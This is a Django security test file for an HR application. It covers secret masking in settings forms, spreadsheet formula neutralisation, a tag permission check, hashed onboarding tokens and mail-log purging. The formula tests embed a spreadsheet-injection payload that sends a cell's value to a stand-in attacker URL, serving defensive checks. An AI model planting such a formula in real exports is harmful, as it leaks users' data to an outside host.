"""Saved secrets stay out of settings pages, spreadsheet exports neutralise
formulas without touching numbers, tag creation needs the tag permission,
onboarding portal tokens are stored hashed, and old mail-log rows are purged."""

from __future__ import annotations

import io
import secrets
from datetime import timedelta

import pandas as pd
from django.utils import timezone

from horilla.testkit import make_employee, make_user
from horilla.testkit.factories import make_candidate, make_recruitment
from horilla.tests.security.base import PASSWORD, SecurityProofCase

SECRET = "s3cr3t-VALUE-12345"


class SavedSecretFormTests(SecurityProofCase):
    def _assert_masked_and_kept(self, form_class, instance, field, extra):
        rendered = str(form_class(instance=instance)[field])
        self.assertNotIn(SECRET, rendered)
        self.assertIn('type="password"', rendered)
        data = dict(extra)
        data[field] = ""
        form = form_class(data, instance=instance)
        form.is_valid()
        self.assertEqual(form.cleaned_data.get(field), SECRET)
        data[field] = "replacement-9"
        form = form_class(data, instance=instance)
        form.is_valid()
        self.assertEqual(form.cleaned_data.get(field), "replacement-9")

    def test_meet_client_secret_masked_and_kept(self):
        from horilla_meet.form import GoogleCloudCredentialForm
        from horilla_meet.models import GoogleCloudCredential

        cred = GoogleCloudCredential.objects.create(
            client_id="cid", client_secret=SECRET, redirect_uris="http://x/cb"
        )
        self.assertNotIn(SECRET, cred.get_client_secret_col())
        self._assert_masked_and_kept(
            GoogleCloudCredentialForm,
            cred,
            "client_secret",
            {"client_id": "cid", "redirect_uris": "http://x/cb"},
        )

    def test_ldap_bind_password_masked_and_kept(self):
        from horilla_ldap.forms import LDAPSettingsForm
        from horilla_ldap.models import LDAPSettings

        row = LDAPSettings.objects.create(ldap_server="ldap://h", bind_password=SECRET)
        self._assert_masked_and_kept(
            LDAPSettingsForm,
            row,
            "bind_password",
            {"ldap_server": "ldap://h", "bind_dn": "cn=a", "base_dn": "ou=u"},
        )

    def test_mail_server_password_masked_and_kept(self):
        from base.forms import DynamicMailConfForm
        from base.models import DynamicEmailConfiguration

        row = DynamicEmailConfiguration.objects.create(
            host="smtp.test",
            port=587,
            username="u",
            password=SECRET,
            from_email="a@test.horilla",
            company_id=self.company_a,
        )
        self._assert_masked_and_kept(
            DynamicMailConfForm, row, "password", {"host": "smtp.test", "port": 587}
        )

    def test_biometric_secrets_masked_and_kept(self):
        from biometric.forms import BiometricDeviceForm
        from biometric.models import BiometricDevices

        row = BiometricDevices.objects.create(
            name="d",
            machine_type="anviz",
            bio_password=SECRET,
            api_secret=SECRET,
            api_key=SECRET,
        )
        for field in ("bio_password", "api_secret", "api_key"):
            self._assert_masked_and_kept(
                BiometricDeviceForm, row, field, {"name": "d", "machine_type": "anviz"}
            )

    def test_new_row_still_requires_the_secret(self):
        from horilla_ldap.forms import LDAPSettingsForm

        form = LDAPSettingsForm(
            {"ldap_server": "ldap://h", "bind_dn": "cn=a", "base_dn": "ou=u"}
        )
        self.assertFalse(form.is_valid())
        self.assertIn("bind_password", form.errors)


class FormulaFrameTests(SecurityProofCase):
    PAYLOAD = '=HYPERLINK("http://attacker/?d="&A1,"x")'

    def test_safe_frame_neutralises_text_only(self):
        from horilla.export_safety import safe_frame

        frame = pd.DataFrame(
            {
                "name": [self.PAYLOAD, "+1 call", "plain", "-5"],
                "amount": [-5, 3.5, 0, -1],
                "mixed": [-2, "@cmd", None, "x"],
            }
        )
        out = safe_frame(frame)
        self.assertEqual(out["name"][0], "'" + self.PAYLOAD)
        self.assertEqual(out["name"][1], "'+1 call")
        self.assertEqual(out["name"][2], "plain")
        self.assertEqual(out["name"][3], "-5")
        self.assertEqual(list(out["amount"]), [-5, 3.5, 0, -1])
        self.assertEqual(out["mixed"][0], -2)
        self.assertEqual(out["mixed"][1], "'@cmd")
        self.assertEqual(frame["name"][0], self.PAYLOAD)  # input untouched

    def test_import_error_workbook_is_neutralised(self):
        from django.http import HttpResponse
        from openpyxl import load_workbook

        from base.import_template_data import write_import_xlsx

        response = HttpResponse()
        write_import_xlsx(
            pd.DataFrame({"Name": [self.PAYLOAD], "Amount": [-7]}), response
        )
        sheet = load_workbook(io.BytesIO(response.content))["Sheet1"]
        self.assertEqual(sheet["A2"].value, "'" + self.PAYLOAD)
        self.assertEqual(sheet["B2"].value, -7)

    def test_master_import_sheet_is_neutralised(self):
        from openpyxl import load_workbook

        from master_import.views import _xlsx_bytes

        sheet = load_workbook(
            io.BytesIO(_xlsx_bytes(pd.DataFrame({"A": [self.PAYLOAD], "B": [-1]})))
        )["Sheet1"]
        self.assertEqual(sheet["A2"].value, "'" + self.PAYLOAD)
        self.assertEqual(sheet["B2"].value, -1)


class HelpdeskCreateTagTests(SecurityProofCase):
    URL = "/helpdesk/ticket-create-tag/"

    def test_helpdesk_create_tag_needs_permission(self):
        from base.models import Tags

        response = self.client_as("employee").post(
            self.URL, {"title": "sneaky", "color": "#000000"}
        )
        self.assertNotEqual(response.status_code, 200)
        self.assertFalse(Tags.objects.filter(title="sneaky").exists())

    def test_helpdesk_create_tag_allowed_with_permission(self):
        from base.models import Tags

        response = self.client_as("hr_manager").post(
            self.URL, {"title": "legit", "color": "#000000"}
        )
        self.assertEqual(response.status_code, 200)
        self.assertTrue(Tags.objects.filter(title="legit").exists())


class PortalTokenHashTests(SecurityProofCase):
    @classmethod
    def setUpTestData(cls):
        super().setUpTestData()
        rec = make_recruitment(company=cls.company_a, title="Hash opening")
        cls.candidate = make_candidate(
            recruitment=rec, email="hashhire@test.horilla", name="Hash Hire", hired=True
        )

    def test_issued_token_is_stored_hashed(self):
        from onboarding.models import OnboardingPortal
        from onboarding.views import open_onboarding_portal

        token = secrets.token_hex(15)
        portal = OnboardingPortal(candidate_id=self.candidate)
        portal.issue_token(token)
        portal.save()
        portal.refresh_from_db()
        self.assertNotEqual(portal.token, token)
        self.assertNotIn(token, portal.token)
        self.assertEqual(open_onboarding_portal(token), portal)
        self.assertIsNone(open_onboarding_portal(portal.token))  # hash is not a key
        self.assertIsNone(open_onboarding_portal(secrets.token_hex(15)))

    def test_legacy_plain_token_works_once_then_is_hashed(self):
        from onboarding.models import OnboardingPortal

        token = secrets.token_hex(15)
        portal = OnboardingPortal.objects.create(
            candidate_id=self.candidate, token=token
        )
        self.assertEqual(OnboardingPortal.find_by_token(token), portal)
        portal.refresh_from_db()
        self.assertNotEqual(portal.token, token)
        self.assertEqual(OnboardingPortal.find_by_token(token), portal)


class MailLogPurgeTests(SecurityProofCase):
    def test_old_mail_log_rows_are_purged(self):
        from base.models import EmailLog
        from base.scheduler import purge_old_email_logs

        def row(subject):
            return EmailLog._base_manager.create(
                subject=subject,
                body="b",
                from_email="a@test.horilla",
                to="b@test.horilla",
                status="sent",
            )

        old, fresh = row("old"), row("fresh")
        EmailLog._base_manager.filter(pk=old.pk).update(
            created_at=timezone.now() - timedelta(days=400)
        )
        self.assertEqual(purge_old_email_logs(), 1)
        remaining = set(EmailLog._base_manager.values_list("subject", flat=True))
        self.assertEqual(remaining, {"fresh"})
